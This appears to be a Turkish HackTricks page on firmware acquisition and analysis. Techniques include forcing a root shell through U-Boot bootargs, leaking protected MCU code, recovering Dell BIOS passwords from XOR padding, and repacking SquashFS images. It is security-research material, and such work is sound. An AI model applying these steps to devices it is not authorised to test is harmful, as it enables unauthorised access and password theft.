# <span class="translation-source-anchor" id="firmware-analysis"></span>Donanım Yazılımı Analizi

{{#include ../../banners/hacktricks-training.md}}

Bir DDS/RTPS hizmet erişim zincirindeki donanım yazılımı şifre çözme adımı için [Unitree UPK birleşik pivotuna](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access) bakın.

## <span class="translation-source-anchor" id="introduction"></span>**Giriş**

### <span class="translation-source-anchor" id="related-resources"></span>İlgili kaynaklar

Açık donanım arayüzlerinden veri edinmek için [UART konsoluyla desteklenen donanım yazılımı dökümü alma](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) ve [SPI flash dökümü alma](../hardware-hacking/spi.md#dumping-firmware-from-eeproms) konularına bakın. Konsola erişmeden önce önyükleme sırasında tekrarlanabilir bir UART kaydı almak için [SCPI denetimli güç ve osiloskopla veri edinme](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi) konusuna bakın.

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Donanım yazılımı, donanım bileşenleri ile kullanıcıların etkileşimde bulunduğu yazılım arasındaki iletişimi yönetip kolaylaştırarak cihazların doğru şekilde çalışmasını sağlayan temel yazılımdır. Kalıcı bellekte saklanır; böylece cihaz, açıldığı andan itibaren gerekli yönergelere erişebilir ve işletim sistemi başlatılabilir. Donanım yazılımını incelemek ve olası değişiklikler yapmak, güvenlik açıklarını belirlemede kritik bir adımdır.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Bilgi Toplama**

**Bilgi toplama** , bir cihazın yapısını ve kullandığı teknolojileri anlamak için kritik bir ilk adımdır. Bu süreçte şu konularda veri toplanır:

- İşlemci mimarisi ve çalıştırdığı işletim sistemi
- Önyükleyiciyle ilgili ayrıntılar
- Donanım yerleşimi ve veri sayfaları
- Kod tabanı ölçümleri ve kaynak konumları
- Harici kitaplıklar ve lisans türleri
- Güncelleme geçmişleri ve mevzuata uygunluk sertifikaları
- Mimari ve akış diyagramları
- Güvenlik değerlendirmeleri ve belirlenen güvenlik açıkları

Bu amaçla **açık kaynak istihbaratı (OSINT)** araçları çok değerlidir. Ayrıca, mevcut açık kaynaklı yazılım bileşenlerini manuel ve otomatik inceleme süreçleriyle analiz etmek de önemlidir. [Coverity Scan](https://scan.coverity.com) ve [Semmle’nin LGTM](https://lgtm.com/#explore) gibi araçlar, olası sorunları bulmak için kullanılabilecek ücretsiz statik analiz olanağı sunar.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Donanım Yazılımını Edinme**

Donanım yazılımı, her birinin karmaşıklık düzeyi farklı olan çeşitli yöntemlerle edinilebilir:

- Kaynağından (**doğrudan** ) edinme (geliştiriciler, üreticiler)
- Sağlanan yönergeleri izleyerek **derleme**
- Resmî destek sitelerinden **indirme**
- Barındırılan aygıt yazılımı dosyalarını bulmak için **Google dork** sorgularını kullanma
- [S3Scanner](https://github.com/sa7mon/S3Scanner) gibi araçlarla **bulut depolamaya** doğrudan erişme
- Ortadaki adam teknikleriyle **güncellemeleri** yakalama
- **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) veya **PICit** gibi bağlantılar üzerinden aygıttan **çıkarma**
- Aygıt iletişimi içindeki güncelleme isteklerini **dinleme**
- **Sabit kodlanmış güncelleme uç noktalarını** belirleme ve kullanma
- Önyükleyiciden veya ağdan **döküm alma**
- Diğer tüm yöntemler başarısız olduğunda, uygun donanım araçlarını kullanarak depolama yongasını **sökme ve okuma**

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Yalnızca UART günlükleri: Flash bellekteki U-Boot ortam değişkenleri aracılığıyla kök kabuğunu zorla açma

UART RX yok sayılıyorsa (yalnızca günlükler), U-Boot ortam blob'unu çevrimdışı olarak **düzenleyerek** yine de bir init kabuğunu zorla açabilirsiniz:<sup>[[6]](#references)</sup>

1. SOIC-8 klipsi ve programlayıcıyla SPI Flash dökümü alın (3.3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. U-Boot ortam bölümü bulun, `bootargs` içine `init=/bin/sh` ekleyin ve blob için **U-Boot ortam CRC32 değerini yeniden hesaplayın** .
3. Yalnızca ortam bölümünü yeniden flaşlayıp yeniden başlatın; UART'ta bir kabuk görünmelidir.

Bu yöntem, önyükleyici kabuğunun devre dışı bırakıldığı ancak ortam bölümüne harici Flash erişimiyle yazılabildiği gömülü aygıtlarda kullanışlıdır.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Güvenlik duvarı kopyalama görevi aracılığıyla korumalı kodu ifşa etme

Bazı MCU'lar, korumasız uygulama kodunun korumalı Flash'ı doğrudan okumak yerine korumalı bölge ağ geçidini çağırmasına izin verir. Uygulama kodu yürütme yetkisi elde ettikten sonra, her ağ geçidi görevini ayrı bir bellek aktarım ilkeli olarak inceleyin. Cypherock X1 vakasında, STM32L4 Güvenlik Duvarı çağrı geçidi bir görev, harici bir `data` işaretçisi, uzunluk ve korumalı bir `address` kabul ediyordu. Bir yazma görevi, `data` kaynak işaretçisinin Güvenlik Duvarı Kod alanını göstermesini reddedemedi. Çağıran taraf bu kodu doğrudan okuyamıyordu; ancak ağ geçidinin kendisi kodu, izin verilen bir okuma görevinin açığa çıkardığı korumalı uçucu olmayan depolama alanına kopyalayabiliyordu.<sup>[[15]](#references)</sup>

Bu tür bir ifşayı yeniden üretmek için karşılık gelen bir okuma görevine sahip, yazılabilir bir korumalı depolama sayfası belirleyin; yazma kaynağını art arda gelen korumalı kod adreslerine ayarlayın ve arabelleğe alınan baytları okuyun. Yazma işlemlerini tekrarlamadan önce depolama ortamını kontrol edin: bu vakada ortam Flash bellekti, bu nedenle sayfanın yeniden kullanılmadan önce silinmesi gerekiyordu. Araştırmacılar, geçerli Güvenli Veri Depolama içeriğini silip geri yükleyen bir yordam kullandı; ardından cüzdan verilerinin üzerine yazmak yerine kodu kalan boş alana yerleştirdi. Bunun için MCU’da kod yürütülmesi ve erişilebilir bir çağrı geçidi gerekir; kimlik doğrulaması yapılmamış bir ana bilgisayardan doğrudan okuma atlatması değildir.<sup>[[15]](#references)</sup>

Kurtarılan kod, [ürün yazılımı güncellemesi ve önyükleme bütünlüğüne ilişkin güven açıklarını](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata) ortaya çıkarabilir.<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Ürün yazılımını analiz etme

Artık **ürün yazılımına** sahip olduğunuza göre, nasıl ele alacağınızı belirlemek için hakkında bilgi çıkarmanız gerekir. Bunun için kullanabileceğiniz çeşitli araçlar:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Bu araçlarla fazla bir şey bulamazsanız, görüntünün **entropisini** `binwalk -E <bin>` ile kontrol edin; entropi düşükse şifrelenmiş olma olasılığı düşüktür. Entropi yüksekse büyük olasılıkla şifrelenmiştir (veya bir şekilde sıkıştırılmıştır).

Ayrıca, **ürün yazılımına gömülü dosyaları** çıkarmak için şu araçları kullanabilirsiniz:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Ya da dosyayı incelemek için [**binvis.io**](https://binvis.io/#/) ([kod](https://code.google.com/archive/p/binvis/)) kullanabilirsiniz.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Harici flaştaki ham görüntü varlıkları

Harici bir SPI dökümü, MCU’nun yürütülebilir ürün yazılımını içermek zorunda değildir. Cortex-M hedefinde, olası her kod bölgesinin başlangıcını aygıt bellek haritasıyla karşılaştırın: normal bir vektör tablosu, makul bir SRAM yığın işaretçisiyle ve yürütülebilir bellekteki bir sıfırlama işleyicisi adresiyle başlar. Sıfır ofsetinde vektör tablosu bulunmaması, tek başına yonganın tamamında kod olmadığını kanıtlamaz; diğer ofsetleri ve önyükleme düzenini inceleyin. `binwalk` bir kapsayıcı bulamazsa ham baytları inceleyin ve [kodu çözülmüş SPI yakalamasındaki](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) flaş okuma adreslerini yeni ekranlar yükleyen işlemlerle ilişkilendirin.<sup>[[14]](#references)</sup>

Ekran varlıklarının bulunduğu bir bölge için PNG/JPEG olduğunu varsaymak yerine olası piksel biçimlerini ve boyutları deneyin. İncelenen aygıtta **80×160 RGB565 little-endian** kareler kullanılıyordu: piksel başına iki bayt olduğundan bir kare **25.600 bayttır** (25 KiB), 24 kilobit değil. Kodu çözülmüş bir flaş okuma adresi, ekran varlığının ofsetini belirledi; araştırmacı hazırladığı bir görüntüyü `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb` ile dönüştürdü, özgün dökümde aynı boyuttaki varlığı değiştirdi, `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` ile yazdı ve ekranda yeni görüntüyü doğruladı. Bu, MCU’nun dahili ürün yazılımının çıkarıldığını veya yeniden flaşlandığını değil, *harici ekran varlıklarının* yazılabildiğini gösterir. Özgün dökümü saklayın ve herhangi bir yazma işleminden önce boyutları, bayt sırasını, ofseti ve değiştirme uzunluğunu doğrulayın.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Farklılaştırmalı flaş analizi ve kurtarılabilir XOR gizli anahtar depoları

Bir ürün yazılımı ayarının belgelenmiş bir depolama biçimi yoksa, önce birbiriyle eşleşen birkaç flaş okuması alın, **tam olarak bir** ayarı değiştirin, ardından yonganın tamamını yeniden dökümleyip ofsetleri karşılaştırın. Deneyi kontrollü değerlerle tekrarlamak, ayar değişikliklerini sayaçlardan ve yazma üst verilerinden ayırt etmenizi sağlar; verilerin yerinde değil de yeni ofsetlerde değişmesi, yalnızca sona eklemeli veya günlük yapılı bir depolamaya işaret eder. Silinmiş/mezar taşıyla işaretlenmiş girdileri saklayın; yük verileri kurtarılabilir durumda kalabilir.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Bölgeyi bulduktan sonra, `binwalk` gibi araçlarla ürün yazılımı modüllerini çıkarın ve yazıcıyı/doğrulayıcıyı Ghidra'da tersine mühendislikle inceleyin. Şemayı yalnızca şifreli metin örüntülerinden çıkarsamak yerine, kodda alan sınırlarını, dolguyu, anahtar indekslemesini ve anahtar türetmeyi doğrulayın.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Şifrelenmiş sıfır dolgudan anahtarları kurtarma

[XOR tabanlı şifreleme](../../crypto/symmetric/#xor-based-encryption) bölümünde açıklandığı gibi, bilinen açık metin aynı konumlardaki anahtar akışı baytlarını ortaya çıkarır. Sıfır dolgusu yinelenen bir XOR anahtarının tüm indekslerini kapsadığında, sabit boyutlu bir alan özellikle savunmasızdır: şifrelenmiş dolgu, anahtar baytlarını doğrudan açığa çıkarır; çünkü `0x00 XOR key_byte = key_byte`. Anahtarın tüm indeksleri kapsanıyorsa, şifreli metnin sonundan anahtarı yeniden oluşturun ve içi doldurulmuş baytların şifresini çözün.<sup>[[12]](#references)</sup>

Dell'in savunmasız DVAR BIOS parolası biçimi buna somut bir örnektir: 32 baytlık bir alanın `0` numaralı baytı açık metindir, `1..31` numaralı baytlar ise yinelenen 20 baytlık bir anahtar kullanır.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Parola uzunluğu `L` olduğunda, `L..31` konumları XOR işleminden önce sıfırdı. `L <= 12` olduğunda bu konumlar anahtarın tüm indekslerini kapsar; böylece brute force kullanmadan anahtarın tamamı ve parola kurtarılır:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Geçmiş kayıtlardan anahtarları çıkarın

Her kaydı bağımsız olarak incelemeyin. DVAR anahtarı yaklaşık olarak `modified_md5(device_seed || variable_GUID || password[0])` biçiminde türetilir: cihaz tohumu ve GUID sabittir; parolaya bağlı tek girdi ise açık olan ilk bayttır. Böylece cihaz başına en fazla 256 anahtar elde edilir ve aynı baytla başlayan kayıtlar aynı anahtarı paylaşır. Etkin ve silinmiş kayıtları bu bayta göre gruplandırın; kısa bir geçmiş kaydı, dolgu aracılığıyla anahtarın tamamını sızdırabilir ve kendi dolgusu yetersiz olan güncel, daha uzun bir kaydın şifresini çözebilir. Bu nedenle parola değişimi, eski şifreli metin silinmek yerine tombstone ile işaretlendiğinde riski artırabilir.<sup>[[12]](#references)</sup>

[`dellpwn`](https://github.com/R3n5k1/dellpwn) aracı DVAR'ı bulur, olası kayıtları doğrular, parolaları kurtarır ve ham depolanmış/anahtar baytlarını görüntüleyebilir. Aracı bir checkout üzerinden derleyin ve doğrulanmış bir flash imajını aşağıdaki gibi tarayın:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Özel ayrıştırıcılar için kayıt yapısını, yazdırılabilir karakter kısıtlarını, sıfır dolgu kontrollerini, anahtar entropisini ve anahtarın tekrarlandığı konumlardaki tutarlılığı kullanarak yanlış pozitifleri eleyin. Yinelenen dökümlerde her yazma işleminde seyrek bit değişimleri görülüyorsa, gözlemlenen maskeleri sıralayın ve düzeltmeleri bu kısıtlara göre derecelendirin; ancak sezgisel çıktıyı kesin kurtarma gibi sunmak yerine belirsiz karakterleri belirtin.<sup>[[12]](#references)</sup>

Parola doğrulayıcıları, geri alınabilir şifreli metin yerine tuz eklenmiş, yinelemeli, tek yönlü bir karma değer saklamalıdır; günlük yapılı depolama sistemleri ise geçersiz kılınmış gizli verileri güvenli biçimde kaldırmalıdır.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Dosya Sistemini Alma

Önceki yorumlarda açıklanan `binwalk -ev <bin>` gibi araçlarla **dosya sistemini çıkarmış** olmanız gerekir.\
Binwalk genellikle dosya sistemini **dosya sistemi türünün adıyla adlandırılmış bir klasörün** içine çıkarır; bu türler genellikle şunlardan biridir: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Dosya Sistemini Elle Çıkarma

Bazen binwalk, imza listesinde **dosya sisteminin sihirli baytını bulundurmaz**. Bu durumlarda binwalk'ı kullanarak **dosya sisteminin ofsetini bulun ve sıkıştırılmış dosya sistemini ikili dosyadan ayıklayın** ; ardından aşağıdaki adımları izleyerek dosya sistemini türüne göre **elle çıkarın** .

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Squashfs dosya sistemini ayıklamak için aşağıdaki **dd komutunu** çalıştırın.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Alternatif olarak aşağıdaki komut da çalıştırılabilir.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- squashfs için (yukarıdaki örnekte kullanılmıştır)

`$ unsquashfs dir.squashfs`

İşlem tamamlandığında dosyalar "`squashfs-root`" dizininde bulunur.

- CPIO arşiv dosyaları

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- jffs2 dosya sistemleri için

`$ jefferson rootfsfile.jffs2`

- NAND flaşlı ubifs dosya sistemleri için

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Ham bir flash imajındaki SquashFS kök dosya sistemini yeniden paketleme

Ham bir flash dökümündeki SquashFS kök dosya sistemini değiştirmek için hedefin bölüm tablosundan bölümün başlangıç ve uzunluk bilgilerini alın, ardından yalnızca bu bölgeyi ayırın. Belgelenen 128 MiB'lık Contra Pocket Player dökümünde kök dosya sistemi LBA 32768'de başlar ve 133120 adet 512 baytlık sektör (65 MiB) uzunluğundadır. Özgün gzip sıkıştırmasını ve 131072 baytlık blok boyutunu kullanarak yeniden oluşturun. Tam dökümün bir kopyasına yazmadan önce sonucun bölüme sığdığını kontrol edin. Son RockUSB yazma işlemi cihaza özeldir; bu iş akışı diğer cihazlardaki ürün yazılımı imza denetimlerini atlatmaz.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Çıkarma ve yeniden paketleme için büyük/küçük harfe duyarlı bir dosya sistemi kullanın. Bu kök dosya sistemi hem `libMali.so` hem de `libmali.so` sembolik bağlantılarını içerir. Büyük/küçük harfe duyarsız bir macOS biriminde `unsquashfs` ikisini birden oluşturamaz; eksik bağlantı, yeniden flash işleminden sonra RetroArch'ın başlatılmasını engelleyebilir. İmajı yeniden oluşturmadan önce çıkarma işlemi sırasında her iki bağlantının da korunduğunu kontrol edin.<sup>[[20]](#references)</sup>

Bölüm tablosunun yorumlanması için [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table) bölümüne bakın. İmza doğrulaması hakkında bağlam için [Ürün Yazılımı Bütünlüğü](firmware-integrity.md) bölümüne bakın.

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Bölünmüş gömülü kök dosya sistemlerini yeniden oluşturma

Ham bir eMMC/SSD dökümü geçerli bir dosya sistemi başlığı içeriyor, ancak meta veri ofsetleri nominal bölüm sınırlarını aşıyorsa bunu hemen bozuk olarak sınıflandırmayın. Gömülü önyükleme kodu, Device Mapper ile birden fazla fiziksel aralıktan gerçek kök aygıtını oluşturabilir; bu nedenle tek bir GPT bölümünü çıkarmak yalnızca ilk parçayı verir.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Medya görüntüsünün tamamını ilk değerlendirmeden geçirin

Önce edinimin tamamlandığını, boyutun sabit olduğunu ve görüntü dosyasını hâlâ hiçbir yazıcının tutmadığını doğrulayın. Dosya adı bir başlangıç/bitiş adresi içeriyorsa bu aralığı gerçek bayt sayısıyla karşılaştırın. GPT'yi salt okunur modda kurtarın ve yalnızca gereken aralığı bağlayın; iş istasyonunda güvenilmeyen bir fiziksel birime karşı `vgchange -ay` komutunu **çalıştırmayın** , çünkü birim grubu çakışmaları ve istenmeyen yazma işlemleri olasıdır.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Özgün başlatma mantığının veya bir LVM yığınının görüntünün tamamını görmesi gerekiyorsa, geçici bir VM kullanmayı tercih edin. Standart bir önyükleme bölümündeki eski önyükleme günlükleri özellikle yararlıdır: önyükleyici özel kapsayıcı ofsetlerini, bileşen uzunluklarını, yuva seçimini, hizalama kurallarını ve imza doğrulamasını kaydetmiş olabilir. Gömülü bir komut satırını/çekirdeği/initramfs'i bu değerleri kullanarak çıkarın; ardından her çıktıyı `file`, sihirli baytlar ve `binwalk` ile ayrı ayrı doğrulayın. Kapsayıcının sonuna kadar okumak, initrd'yi, bir ACPI nesnesini, veya imzayı yanlışlıkla çekirdeğe ekleyebilir.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Önyükleme anındaki blok eşlemesini kurtarın

Çekirdeğin initramfs'ini çıkarın ve `/init` dosyasını ve varsa depolama kitaplıklarını tersine mühendislikle inceleyin. [Tersine Mühendislik Araçları ve Temel Yöntemler](../../reversing/reversing-tools-basic-methods/) bölümünde, `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` ve bölüm yollarına yönelik dizge başvurularını izleyin; ardından etkin A/B yuvasını seçen ve eşleme tablosunu oluşturan kodun izini sürün. radare2 için yararlı başlangıç noktaları: `r2 -A init`, `afl`, `pdf @ main` ve `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Doğrusal hedef, sanal aygıtın ardışık aralıklarını bir veya daha fazla arka uç aygıtındaki aralıklarla eşler. Kurtarılan iki segmentli bir tablo genellikle şu biçimdedir (tüm konumlar ve uzunluklar 512 baytlık sektör cinsindendir):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Tamsayı genişliği, kaydırmalar ve birim dönüşümleri dâhil olmak üzere makine kodundaki aritmetiği aynen yeniden uygulayın. Örneğin, aşağıdaki ifade bayt boyutunu önce 4 KiB sınırına aşağı yuvarlar, ancak bundan sonra 512 baytlık sektörlere dönüştürür; bunu `p4_bytes // 512` ile değiştirmek, bölüm sayfa hizalı olmadığında seçilen son kısmı `p4_bytes % 4096` kadar kaydırır.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Tüm medya dökümünü belleğe yüklemek yerine, aralıkları tablo sırasına göre sınırlı boyutlardaki parçalar hâlinde kopyalayarak düz bir analiz görüntüsü oluşturun. Bu yöntem ayrıca ana makinede eşleyici aygıtları oluşturulmasını önler. GPT'den türetilen ofsetleri, tersine çevrilmiş sektör sayılarını ve ortaya çıkan çıktı uzunluğunu ayrı ayrı doğrulayın.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Bozulmayı sabit bir yeniden oluşturma hatasından ayırt edin

SquashFS için `hsqs` sihirli değerini kontrol edin ve `unsquashfs`'i çalıştırmadan önce süper bloktaki 40. ofsette bulunan little-endian 64 bitlik `bytes_used` alanını çözümleyin. Çıkarma işlemi birbiriyle ilgisiz birkaç yapıda başarısız olursa, beklenen konumların çevresindeki geniş bir aralıkta arama yapın ve güçlü yapısal adaylar arayın: açılabilir bir meta veri bloğu, art arda gelen birkaç geçerli dizin girdisi, makul inode alanları, inode sayısıyla tutarlı bir kök inode'u veya geçerli bir bütünlük meta verisi yapısı. Tek bir sihirli eşleşme yeterli değildir.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Aynı işaretli delta bağımsız yapıları (örneğin dizin meta verilerini ve bir verity kaydını) geçerli hâle getiriyorsa, olası neden eksik baytlar değil, sistematik bir segment başlangıç hatasıdır. Yetim kurtarma veya dosya sistemi meta verilerini yamalama girişiminde bulunmadan önce, tersine çevrilmiş aritmetiğe dönün; atılmış kalanları, işaretli/işaretsiz sayı kullanımını, taşmayı veya sektör/sayfa yuvarlamasını araştırın.<sup>[[9]](#references)</sup>

Son olarak, koruma sınırlarını birbirinden ayrı tutun: TPM'ye mühürlenmiş LUKS birimleri veri gizliliğini korurken, imzalı bir dm-verity eşlemesi kök dosya sisteminin bütünlüğünü korur. Bir yazılım TPM'si, özgün fiziksel TPM'ye mühürlenmiş bir anahtarı kurtaramaz; verity doğrulamasını atlayan, yalnızca araştırma amaçlı bir init üzerinden değiştirilmiş SquashFS'yi başlatmak da imzasını taklit etmez veya dm-verity'yi bozmaz.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Ürün Yazılımını Analiz Etme

Ürün yazılımı elde edildiğinde, yapısını ve olası güvenlik açıklarını anlamak için onu incelemek gerekir. Bu süreçte, ürün yazılımı imajındaki değerli verileri analiz etmek ve çıkarmak için çeşitli araçlar kullanılır.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>İlk Analiz Araçları

Ürün yazılımı analiz araçları ve ilgili kaynaklar hakkında daha fazla bilgi için [Üçüncü Taraf Araçlar ve Kaynaklar bölümündeki ürün yazılımı kısmına](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware) bakın.

İkili dosyayı (şöyle anılacaktır: `<bin>`) ilk incelemede kullanmak üzere bir dizi komut sunulmuştur. Bu komutlar dosya türlerini belirlemeye, dizeleri çıkarmaya, ikili verileri analiz etmeye ve bölüm ile dosya sistemi ayrıntılarını anlamaya yardımcı olur:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

İmajın şifreleme durumunu değerlendirmek için `binwalk -E <bin>` ile **entropi** kontrol edilir. Düşük entropi şifreleme olmadığını, yüksek entropi ise olası şifreleme veya sıkıştırmayı gösterir.

**Gömülü dosyaları** çıkarmak için **file-data-carving-recovery-tools** belgeleri ve dosya inceleme amacıyla **binvis.io** gibi araç ve kaynaklar önerilir.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Dosya Sistemini Çıkarma

`binwalk -ev <bin>` kullanılarak dosya sistemi genellikle çıkarılabilir ve çoğunlukla dosya sistemi türünün adını taşıyan bir dizine (ör. squashfs, ubifs) yerleştirilir. Ancak **binwalk** , sihirli baytlar eksik olduğu için dosya sistemi türünü tanıyamadığında elle çıkarma gerekir. Bunun için `binwalk` ile dosya sisteminin konumu belirlenir, ardından dosya sistemini ayıklamak için `dd` komutu kullanılır:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Daha sonra, dosya sistemi türüne (ör. squashfs, cpio, jffs2, ubifs) bağlı olarak içeriği elle çıkarmak için farklı komutlar kullanılır.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Dosya Sistemi Analizi

Dosya sistemi çıkarıldıktan sonra güvenlik açıkları aranır. Güvenli olmayan ağ hizmetleri, sabit kodlanmış kimlik bilgileri, API uç noktaları, güncelleme sunucusu işlevleri, derlenmemiş kodlar, başlangıç betikleri ve çevrimdışı analiz için derlenmiş ikili dosyalar incelenir.

İncelenmesi gereken **önemli konumlar** ve **öğeler** şunlardır:

- Kullanıcı kimlik bilgileri için **etc/shadow** ve **etc/passwd**
- **etc/ssl** içindeki SSL sertifikaları ve anahtarları
- Olası güvenlik açıkları açısından yapılandırma ve betik dosyaları
- Daha ayrıntılı analiz için gömülü ikili dosyalar
- Yaygın IoT cihazı web sunucuları ve ikili dosyaları

Dosya sistemindeki hassas bilgileri ve güvenlik açıklarını ortaya çıkarmaya yardımcı olan çeşitli araçlar:

- Hassas bilgi aramak için [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) ve [**Firmwalker**](https://github.com/craigz28/firmwalker)
- Kapsamlı ürün yazılımı analizi için [**Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core)
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), ve statik ve dinamik analiz için [**EMBA**](https://github.com/e-m-b-a/emba)

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Derlenmiş İkili Dosyalarda Güvenlik Kontrolleri

Dosya sisteminde bulunan hem kaynak kodu hem de derlenmiş ikili dosyalar güvenlik açıklarına karşı incelenmelidir. Unix ikili dosyaları için **checksec.sh** ve Windows ikili dosyaları için **PESecurity** gibi araçlar, istismar edilebilecek korumasız ikili dosyaları belirlemeye yardımcı olur.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Türetilmiş URL belirteçleri aracılığıyla bulut yapılandırmasını ve MQTT kimlik bilgilerini elde etme

